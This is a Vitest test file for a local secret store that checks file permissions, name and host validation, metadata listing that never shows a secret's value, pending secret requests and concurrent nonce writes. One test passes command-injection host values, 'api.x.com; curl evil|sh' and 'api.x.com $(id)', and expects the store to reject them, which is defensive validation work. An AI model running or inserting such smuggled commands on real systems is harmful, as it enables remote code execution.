import { execFile } from 'node:child_process';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import * as store from '../../../scripts/lib/secret-store.mjs';

const STORE_MODULE = pathToFileURL(join(import.meta.dirname, '../../../scripts/lib/secret-store.mjs')).href;

let dir: string;

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'secret-store-'));
});

afterEach(() => {
  rmSync(dir, { recursive: true, force: true });
});

describe('secret store', () => {
  it('writes store.json with mode 0600 in a 0700 directory, creating the directory and tightening an open one', () => {
    const created = join(dir, 'secrets');
    store.setSecret(created, { name: 'STRIPE_KEY', kind: 'env', value: 'sk-test-1234' });
    expect(statSync(join(created, 'store.json')).mode & 0o777).toBe(0o600);
    expect(statSync(created).mode & 0o777).toBe(0o700);

    const open = join(dir, 'open');
    mkdirSync(open, { mode: 0o755 });
    chmodSync(open, 0o755);
    store.setSecret(open, { name: 'STRIPE_KEY', kind: 'env', value: 'sk-test-1234' });
    expect(statSync(open).mode & 0o777).toBe(0o700);
  });

  it('lists name, kind, hosts and updatedAt, never the value', () => {
    const meta = store.setSecret(dir, { name: 'STRIPE_KEY', kind: 'env', value: 'sk-test-1234', allowedHosts: ['api.stripe.com'] }, 1000);
    expect(meta).toEqual({ name: 'STRIPE_KEY', kind: 'env', allowedHosts: ['api.stripe.com'], updatedAt: new Date(1000).toISOString() });
    const listed = JSON.stringify(store.listSecrets(dir));
    expect(listed).toContain('STRIPE_KEY');
    expect(listed).not.toContain('sk-test-1234');
  });

  it('rejects a name outside ^[A-Z][A-Z0-9_]{1,63}$', () => {
    for (const name of ['bad name', 'lower', 'A', '1ABC', 'X'.repeat(65)]) {
      expect(() => store.setSecret(dir, { name, kind: 'env', value: 'v' }), name).toThrow(/invalid secret name/);
    }
  });

  it('rejects an unknown kind and a malformed host', () => {
    expect(() => store.setSecret(dir, { name: 'ABC', kind: 'plain', value: 'v' })).toThrow(/kind/);
    expect(() => store.setSecret(dir, { name: 'ABC', kind: 'env', value: 'v', allowedHosts: ['https://x.y'] })).toThrow(/host/);
  });

  it('takes at most 32 distinct hosts for one secret, and counts a repeated host once', () => {
    const hosts = Array.from({ length: 32 }, (_, index) => `h${index}.example.test`);
    expect(store.normalizeHosts([...hosts, hosts[0]])).toHaveLength(32);
    expect(() => store.setSecret(dir, { name: 'ABC_KEY', kind: 'env', value: 'v', allowedHosts: [...hosts, 'extra.example.test'] })).toThrow(/at most 32/);
    expect(() => store.normalizeHosts(Array.from({ length: 200_000 }, (_, index) => `h${index}.example.test`))).toThrow(/at most 32/);
  });

  it('replaces the value and moves updatedAt on a second set', () => {
    store.setSecret(dir, { name: 'ABC_KEY', kind: 'env', value: 'first-value' }, 1000);
    const second = store.setSecret(dir, { name: 'ABC_KEY', kind: 'env', value: 'second-value' }, 2000);
    expect(second.updatedAt).toBe(new Date(2000).toISOString());
    expect(store.listSecrets(dir)).toHaveLength(1);
    expect(readFileSync(join(dir, 'store.json'), 'utf8')).toContain('second-value');
  });

  it('deletes an entry and reports whether one existed', () => {
    store.setSecret(dir, { name: 'ABC_KEY', kind: 'env', value: 'v' });
    expect(store.deleteSecret(dir, 'ABC_KEY')).toBe(true);
    expect(store.deleteSecret(dir, 'ABC_KEY')).toBe(false);
    expect(store.listSecrets(dir)).toEqual([]);
  });

  it('answers a request with pending until the value is stored, then with the metadata', () => {
    const pending = store.requestSecret(dir, { name: 'ABC_KEY', reason: 'deploy token', allowedHosts: ['example.com'] }, 1000);
    expect(pending).toEqual({ state: 'pending', name: 'ABC_KEY', command: 'omc secret set ABC_KEY --host example.com' });
    store.setSecret(dir, { name: 'ABC_KEY', kind: 'env', value: 'v' }, 2000);
    const stored = store.requestSecret(dir, { name: 'ABC_KEY', reason: 'deploy token' }, 3000);
    expect(stored).toEqual({ state: 'stored', name: 'ABC_KEY', kind: 'env', allowedHosts: [], updatedAt: new Date(2000).toISOString() });
    expect(JSON.stringify(stored)).not.toContain('"value"');
  });

  it('keeps the newest 32 pending requests and drops the oldest', () => {
    for (let i = 0; i < 40; i += 1) store.requestSecret(dir, { name: `REQ${i}`, reason: 'r', allowedHosts: [] }, i);
    const names = store.listRequests(dir).map((r) => r.name);
    expect(names).toHaveLength(32);
    expect(names[0]).toBe('REQ8');
    expect(names[31]).toBe('REQ39');
  });

  it('refuses a request whose host is a shell command or a URL, and records nothing', () => {
    for (const host of ['api.x.com; curl evil|sh', 'https://api.x.com', 'api.x.com $(id)', 'api x.com']) {
      expect(() => store.requestSecret(dir, { name: 'STRIPE_KEY', reason: 'charge test', allowedHosts: [host] })).toThrow(/invalid host/);
    }
    expect(store.listRequests(dir)).toEqual([]);
  });

  it('keeps every nonce when two processes issue nonces at the same time', async () => {
    store.setSecret(dir, { name: 'ABC_KEY', kind: 'env', value: 'v' });
    const script = `import { issueNonce } from ${JSON.stringify(STORE_MODULE)};\n`
      + `for (let i = 0; i < 80; i += 1) issueNonce(${JSON.stringify(dir)}, 'ABC_KEY');\n`;
    const run = () => new Promise<void>((resolve, reject) => {
      execFile('node', ['--input-type=module', '-e', script], { timeout: 60_000 }, (error) => (error ? reject(error) : resolve()));
    });
    await Promise.all([run(), run()]);
    expect(store.readStore(dir).nonces).toHaveLength(160);
  });
});
